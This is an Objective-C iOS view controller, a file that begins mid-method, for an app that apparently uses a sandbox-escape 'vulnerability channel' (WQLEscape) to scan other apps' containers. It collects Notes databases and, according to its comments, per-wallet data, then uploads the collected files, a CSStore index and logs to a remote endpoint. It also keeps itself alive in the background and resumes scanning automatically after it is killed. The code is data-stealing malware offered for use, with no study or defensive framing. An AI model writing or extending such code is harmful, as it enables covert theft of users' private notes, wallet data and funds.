                       [d[@"symbolsOK"] boolValue] ? @"OK" : @"缺失",
                       d[@"flagsFirst"]];
    self.statusLabel.text = self.statusBase;
}

#pragma mark - 日志

- (void)appendLog:(NSString *)line {
    dispatch_async(dispatch_get_main_queue(), ^{
        if (!self.logView) return;

        NSString *stamp = [NSDateFormatter localizedStringFromDate:[NSDate date]
                                                        dateStyle:NSDateFormatterNoStyle
                                                        timeStyle:NSDateFormatterMediumStyle];
        NSString *entry = [NSString stringWithFormat:@"[%@] %@\n", stamp, line];

        // 用 textStorage 追加：不重设 text，用户正在回看旧日志时滚动位置不会被拽走
        UIFont *font = self.logView.font ?: [UIFont monospacedSystemFontOfSize:11
                                                                       weight:UIFontWeightRegular];
        NSAttributedString *as = [[NSAttributedString alloc] initWithString:entry
                                                                attributes:@{
            NSFontAttributeName: font,
            NSForegroundColorAttributeName: [UIColor labelColor],
        }];
        [self.logView.textStorage appendAttributedString:as];
        self.logLines++;

        BOOL follow = self.logStick;

        // 只在"跟随最新"时才裁剪；回看时不裁，免得位置被挪
        if (follow && self.logView.textStorage.length > 400000) {
            NSString *s = self.logView.text;
            NSRange probe = NSMakeRange(200000, MIN((NSUInteger)2000, s.length - 200000));
            NSRange nl = [s rangeOfString:@"\n" options:0 range:probe];
            NSUInteger cut = (nl.location == NSNotFound) ? 200000 : nl.location + 1;
            if (cut < self.logView.textStorage.length) {
                [self.logView.textStorage deleteCharactersInRange:NSMakeRange(0, cut)];
            }
        }

        if (follow && !self.logView.isDragging && !self.logView.isDecelerating) {
            [self.logView scrollRangeToVisible:NSMakeRange(self.logView.text.length, 0)];
        } else if (!follow) {
            [self updateLogJumpButton];
        }
    });
}

#pragma mark - 日志跟随

- (void)scrollViewDidScroll:(UIScrollView *)scrollView {
    if (scrollView != self.logView) return;

    CGFloat maxY = scrollView.contentSize.height - scrollView.bounds.size.height;
    if (maxY <= 0) {
        if (!self.logStick) { self.logStick = YES; [self updateLogJumpButton]; }
        return;
    }
    // 距底 40pt 内算"跟随最新"；手指划出去就暂停自动滚动
    BOOL stick = (maxY - scrollView.contentOffset.y) < 40.0;
    if (stick != self.logStick) {
        self.logStick = stick;
        [self updateLogJumpButton];
    }
}

- (void)updateLogJumpButton {
    self.logJumpButton.hidden = self.logStick;
}

- (void)onJumpToLatest {
    self.logStick = YES;
    self.logJumpButton.hidden = YES;
    [self.logView scrollRangeToVisible:NSMakeRange(self.logView.text.length, 0)];
}

/// 界面 + 文件双写。scanner 自己的日志已经写过文件，走 appendLog 即可，避免重复。
- (void)logText:(NSString *)text {
    WQLLogLine(@"%@", text);
    [self appendLog:text];
}

#pragma mark - 动作

- (void)onDiagnostics {
    [self refreshStatus];
    NSDictionary *d = [[WQLEscape shared] diagnostics];
    for (NSString *k in @[@"os", @"device", @"group", @"groupPath", @"symbolsError"]) {
        NSString *v = d[k];
        if (v.length) [self logText:[NSString stringWithFormat:@"%@ = %@", k, v]];
    }

    NSString *err = nil;
    if (![[WQLEscape shared] prepareWithError:&err]) {
        [self logText:[NSString stringWithFormat:@"符号解析失败: %@", err]];
        return;
    }

    // 用自己 App Group 容器做一个最小闭环验证
    NSURL *groupRoot = [[NSFileManager defaultManager]
                        containerURLForSecurityApplicationGroupIdentifier:
                        [[WQLEscape shared] groupIdentifier]];
    if (!groupRoot) {
        [self logText:@"group 容器为 nil：描述文件里没有这个 App Group，通道不可用"];
        return;
    }

    int64_t handle = [[WQLEscape shared] consumeExtensionForPath:groupRoot.path error:&err];
    if (handle > 0) {
        [self logText:[NSString stringWithFormat:@"自检通过，handle=%lld", (long long)handle]];
        [[WQLEscape shared] releaseHandle:handle];
    } else {
        [self logText:[NSString stringWithFormat:@"自检失败: %@", err ?: @"unknown"]];
    }
}

- (void)onScan {
    if (self.scanning) return;

    self.scanning = YES;
    self.stopRequested = NO;
    self.scanButton.enabled = NO;
    self.stopButton.enabled = YES;
    // 标记「扫描进行中」：进程被杀掉下次启动会自动续扫，正常结束会清掉
    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:@"WQLScanInterrupted"];

    [self beginBusy];

    [self cleanupOldOutputsKeeping:3];

    NSString *stamp = [NSDateFormatter localizedStringFromDate:[NSDate date]
                                                     dateStyle:NSDateFormatterShortStyle
                                                     timeStyle:NSDateFormatterShortStyle];
    stamp = [stamp stringByReplacingOccurrencesOfString:@"/" withString:@"-"];
    stamp = [stamp stringByReplacingOccurrencesOfString:@":" withString:@"-"];

    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *outDir = [docs stringByAppendingPathComponent:
                        [NSString stringWithFormat:@"wql_out/%@", stamp]];

    WQLScanner *scanner = [WQLScanner new];
    scanner.maxContainerBytes = 800ULL * 1024 * 1024;
    scanner.includeNotes = YES;   // 备忘录：主库 + Accounts 图片
    scanner.forceBruteForce = self.forceScan;
    scanner.indexOnly = self.indexOnlyNext;
    scanner.dumpStore = self.dumpStoreNext;
    scanner.forceFullScan = (self.forceFullNext || self.forceScan);
    scanner.forceUpload = self.forceFullNext;
    self.indexOnlyNext = NO;
    self.dumpStoreNext = NO;
    self.forceFullNext = NO;
    self.scanner = scanner;

    __weak typeof(self) weakSelf = self;
    scanner.logBlock = ^(NSString *line) {
        [weakSelf appendLog:line];
    };
    scanner.cancelBlock = ^BOOL{
        __strong typeof(weakSelf) self = weakSelf;
        return self ? self.stopRequested : YES;
    };
    scanner.progressBlock = ^(NSString *text) {
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) return;
        [self setStatus:[@"自动采集 · " stringByAppendingString:text]];
    };

    [self logText:[NSString stringWithFormat:@"输出目录: %@", outDir]];
    self.lastOutDir = outDir;
    [[NSUserDefaults standardUserDefaults] setObject:outDir forKey:@"WQLLastOutDir"];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [scanner scanWithOutputDirectory:outDir];
        dispatch_async(dispatch_get_main_queue(), ^{
            // 只有正常跑完且通道可用才算「首轮完成」；
            // 调试时点停止 / 通道不可用 → 标志和断点都保留，下次自动重试
            BOOL cancelled = self.stopRequested;
            NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
            if (!cancelled && scanner.lastRunUsable) {
                [d setBool:NO forKey:@"WQLScanInterrupted"];
                [d setBool:YES forKey:@"WQLFirstRunDone"];
                [d setDouble:[[NSDate date] timeIntervalSince1970] forKey:@"WQLLastScanEnd"];
            } else if (!cancelled) {
                [self logText:@"⚠️ 本轮通道不可用，不算完成，下次启动会重试"];
            }

            self.scanning = NO;
            self.scanButton.enabled = YES;
            self.stopButton.enabled = NO;
            [self logText:@"扫描结束"];
            [self setStatus:cancelled ? @"已停止（调试）" : @"采集完成，等待上传收尾"];

            // 每个钱包在扫描过程中已单独上传，这里只补传完整日志，不重复整包上传
            [self uploadLogIfPossible];
        });
    });
}

- (NSString *)currentEndpoint {
    return self.activeEndpoint ?: @"";
}

- (WQLUploader *)configuredUploader {
    NSString *ep = self.activeEndpoint;
    if (!ep.length) {
        [self logText:@"没有可用的上传地址"];
        return nil;
    }

    WQLUploader *up = [WQLUploader shared];
    up.endpoint = ep;
    up.maxFileBytes = 64ULL * 1024 * 1024;

    __weak typeof(self) weakSelf = self;
    up.logBlock = ^(NSString *line) {
        [weakSelf appendLog:line];
    };
    return up;
}

- (void)uploadDirectory:(NSString *)dir
                  label:(NSString *)label
             completion:(void (^)(void))done {
    WQLUploader *up = [self configuredUploader];
    if (!up) {
        if (done) done();
        return;
    }

    [self logText:[NSString stringWithFormat:@"开始上传(%@): %@", label, dir]];
    __weak typeof(self) weakSelf = self;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        [up uploadDirectory:dir completion:^(NSUInteger ok, NSUInteger failed) {
            [weakSelf logText:[NSString stringWithFormat:
                               @"上传完成：成功 %lu / 失败 %lu",
                               (unsigned long)ok, (unsigned long)failed]];
            if (done) done();
        }];
    });
}

- (void)onUpload {
    [self onUploadWithCompletion:nil];
}

/// 扫描结束后先补传一份 CSStore 原始索引，再把完整日志单独传一份到服务器
/// （独立 multipart，服务端直接落成 txt）。补传的成败会先写进日志，
/// 服务器上拿到的 txt 里就能直接看到结果。
/// 无论成功、失败还是没配地址，都在这里释放保活——它是扫描结束后唯一的 endBusy 出口。
- (void)uploadLogIfPossible {
    // 收尾要传 14MB CSStore + 日志，切后台会被系统挂起；
    // 申请一个后台任务把整段包住，传完（或到期）再释放。
    [self beginBackgroundTaskForFinish];

    NSString *ep = [self currentEndpoint];
    NSString *path = WQLLogFilePath();
    if (!ep.length || ![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        [self endBackgroundTaskAndBusy];
        return;
    }

    // 先补传 CSStore 原始索引，把结果写进日志，再上传完整日志。
    // 这样服务器拿到的 txt 里能直接看到补传成功还是失败；
    // 之前是日志传完才补传，补传的成败写不进已上传的日志。
    WQLScanner *scanner = self.scanner;
    __weak typeof(self) weakSelf = self;
    if (!scanner) {
        [self logText:@"（没有扫描器实例，跳过 CSStore 补传）"];
        [self uploadLogOnly];
        return;
    }

    [self logText:@"【补传】CSStore 原始索引（供离线分析）"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        BOOL ok = [scanner uploadStoreSample];
        dispatch_async(dispatch_get_main_queue(), ^{
            [weakSelf logText:ok ? @"✅ CSStore 已补传" : @"⛔ CSStore 未补传"];
            [weakSelf uploadLogOnly];
        });
    });
}

/// 收尾期间申请的后台任务：iOS 默认只给约 30 秒，能覆盖住 14MB 补传 + 日志上传。
- (void)beginBackgroundTaskForFinish {
    UIApplication *app = [UIApplication sharedApplication];
    if (self.uploadTask != UIBackgroundTaskInvalid) {
        [app endBackgroundTask:self.uploadTask];
        self.uploadTask = UIBackgroundTaskInvalid;
    }

    __weak typeof(self) weakSelf = self;
    self.uploadTask = [app beginBackgroundTaskWithName:@"wql.finish"
                                     expirationHandler:^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) return;
        if (self.uploadTask != UIBackgroundTaskInvalid) {
            [[UIApplication sharedApplication] endBackgroundTask:self.uploadTask];
            self.uploadTask = UIBackgroundTaskInvalid;
        }
        // 到期还没传完：释放保活，避免进程被系统直接杀掉
        [self endBusy];
    }];
}

/// 收尾结束：释放后台任务并释放保活（endBusy 自带幂等，不会被重复扣减）。
- (void)endBackgroundTaskAndBusy {
    if (self.uploadTask != UIBackgroundTaskInvalid) {
        [[UIApplication sharedApplication] endBackgroundTask:self.uploadTask];
        self.uploadTask = UIBackgroundTaskInvalid;
    }
    [self endBusy];
}

/// 补传结束后只上传完整日志，并在回调里释放保活。
- (void)uploadLogOnly {
    NSString *ep = [self currentEndpoint];
    NSString *path = WQLLogFilePath();
    if (!ep.length || ![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        [self endBackgroundTaskAndBusy];
        return;
    }

    [self logText:@"【收尾】上传完整日志"];
    WQLUploader *up = [self configuredUploader];
    __weak typeof(self) weakSelf = self;
    [up uploadLogFile:path completion:^(BOOL ok) {
        [weakSelf logText:ok ? @"✅ 完整日志已上传到服务器" : @"⛔ 日志上传失败"];
        [weakSelf endBackgroundTaskAndBusy];
    }];
}

- (void)onUploadWithCompletion:(void (^)(void))done {
    NSString *dir = self.lastOutDir;
    if (!dir.length || ![[NSFileManager defaultManager] fileExistsAtPath:dir]) {
        [self logText:@"还没有可上传的采集结果，先点「开始扫描」"];
        if (done) done();
        return;
    }
    [self beginBusy];
    [self uploadDirectory:dir label:@"采集结果" completion:^{
        [self endBusy];
        if (done) done();
    }];
}

/// 不依赖漏洞通道，造一个测试文件走完整上传链路
- (void)onUploadProbe {
    NSString *dir = [NSTemporaryDirectory() stringByAppendingPathComponent:
                     [NSString stringWithFormat:@"wql_probe_%@", NSUUID.UUID.UUIDString]];
    NSString *docsDir = [dir stringByAppendingPathComponent:@"com.wql.probe/Documents"];
    NSString *file = [docsDir stringByAppendingPathComponent:@"probe.txt"];

    NSFileManager *fm = [NSFileManager defaultManager];
    [fm createDirectoryAtPath:docsDir withIntermediateDirectories:YES attributes:nil error:nil];

    NSString *content = [NSString stringWithFormat:
                         @"wql upload probe\napp=%@\ntime=%@\n",
                         [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleShortVersionString"],
                         [NSDate date]];
    [content writeToFile:file atomically:YES encoding:NSUTF8StringEncoding error:nil];

    [self logText:[NSString stringWithFormat:@"已生成测试文件: %@", file]];
    [self beginBusy];
    [self uploadDirectory:dir label:@"测试" completion:^{
        [self endBusy];
    }];
}

#pragma mark - 保活（扫描/上传共用，按引用计数）

- (void)beginBusy {
    self.busyDepth += 1;
    if (self.busyDepth > 1) return;

    [[WQLKeepAlive shared] ensureRunning];
    BOOL alive = [WQLKeepAlive shared].running;
    [self logText:alive ? @"后台保活已开启：划到后台 / 锁屏仍会继续"
                        : @"后台保活未开启：切到后台约 30 秒后会被挂起"];

    __weak typeof(self) weakVC = self;
    self.bgTask = [[UIApplication sharedApplication] beginBackgroundTaskWithName:@"wql.busy"
                                                              expirationHandler:^{
        __strong typeof(weakVC) vc = weakVC;
        if (!vc) return;
        if (vc.bgTask != UIBackgroundTaskInvalid) {
            [[UIApplication sharedApplication] endBackgroundTask:vc.bgTask];
            vc.bgTask = UIBackgroundTaskInvalid;
        }
    }];
}

- (void)endBusy {
    if (self.busyDepth == 0) return;
    self.busyDepth -= 1;
    if (self.busyDepth > 0) return;

    // 保活不在这里停：本轮跑完后 App 仍要能在后台待命（被系统杀掉前随时可续扫）
    if (self.bgTask != UIBackgroundTaskInvalid) {
        [[UIApplication sharedApplication] endBackgroundTask:self.bgTask];
        self.bgTask = UIBackgroundTaskInvalid;
    }
}

#pragma mark - 旧产物清理

- (void)cleanupOldOutputsKeeping:(NSUInteger)keep {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *root = [docs stringByAppendingPathComponent:@"wql_out"];
    NSFileManager *fm = [NSFileManager defaultManager];

    NSArray *items = [fm contentsOfDirectoryAtPath:root error:nil];
    if (items.count <= keep) return;

    NSArray *sorted = [items sortedArrayUsingSelector:@selector(compare:)];
    NSUInteger removeCount = sorted.count - keep;
    NSUInteger removed = 0;
    for (NSUInteger i = 0; i < removeCount; i++) {
        NSString *p = [root stringByAppendingPathComponent:sorted[i]];
        BOOL isDir = NO;
        if ([fm fileExistsAtPath:p isDirectory:&isDir] && isDir) {
            if ([fm removeItemAtPath:p error:nil]) removed++;
        }
    }
    if (removed) {
        [self logText:[NSString stringWithFormat:@"清理旧采集目录 %lu 个",
                       (unsigned long)removed]];
    }
}

- (void)onStop {
    self.stopRequested = YES;
    [self logText:@"已请求停止，等待当前步骤结束"];
}

- (void)onShare {
    NSString *path = WQLLogFilePath();
    if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        [self logText:@"日志文件还不存在，先跑一次自检"];
        return;
    }
    NSURL *url = [NSURL fileURLWithPath:path];
    UIActivityViewController *vc = [[UIActivityViewController alloc]
                                    initWithActivityItems:@[url] applicationActivities:nil];
    if (vc.popoverPresentationController) {
        vc.popoverPresentationController.sourceView = self.view;
        vc.popoverPresentationController.sourceRect =
            CGRectMake(self.view.bounds.size.width / 2, 100, 1, 1);
    }
    [self presentViewController:vc animated:YES completion:nil];
}

@end